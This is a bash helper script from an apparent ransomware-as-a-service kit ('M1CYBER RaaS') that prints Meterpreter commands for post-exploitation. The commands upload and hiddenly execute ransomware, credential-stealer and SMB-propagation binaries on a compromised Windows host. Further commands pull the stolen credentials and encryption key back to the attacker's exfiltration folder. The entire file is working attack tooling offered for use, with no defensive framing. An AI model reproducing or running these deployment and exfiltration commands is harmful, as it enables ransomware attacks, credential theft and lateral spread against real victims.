#!/bin/bash
# M1CYBER RaaS - Deploy Helper
# Displays commands to upload and execute payloads via Meterpreter

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
BUILD_DIR="$SCRIPT_DIR/../build"

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

echo -e "${RED}"
echo "============================================================"
echo "  M1CYBER RaaS - Post-Exploitation Deployer"
echo "============================================================"
echo -e "${NC}"

echo -e "${BLUE}PREREQUISITE:${NC}"
echo -e "${YELLOW}  An active Meterpreter session must be open.${NC}"
echo ""

echo -e "${BLUE}COPY/PASTE THESE COMMANDS IN METERPRETER:${NC}"
echo "------------------------------------------------------------"
echo "mkdir C:\\\\M1CYBER"
echo ""
for exe in Launcher.exe Ransomware.exe CredentialStealer.exe Decryptor.exe SMBPropagation.exe; do
    if [ -f "$BUILD_DIR/$exe" ]; then
        echo "upload \"$BUILD_DIR/$exe\" \"C:\\\\M1CYBER\\\\$exe\""
    fi
done
echo ""
echo "execute -f cmd.exe -a \"/c C:\\\\M1CYBER\\\\Launcher.exe\" -H"
echo "------------------------------------------------------------"
echo ""

echo -e "${BLUE}RETRIEVE STOLEN DATA:${NC}"
echo "------------------------------------------------------------"
echo "download \"C:\\\\Windows\\\\Temp\\\\_stolen_creds_M1CYBER\" \"/tmp/exfil/\""
echo "download \"C:\\\\Windows\\\\Temp\\\\_key_M1CYBER.dat\" \"/tmp/exfil/\""
echo "------------------------------------------------------------"
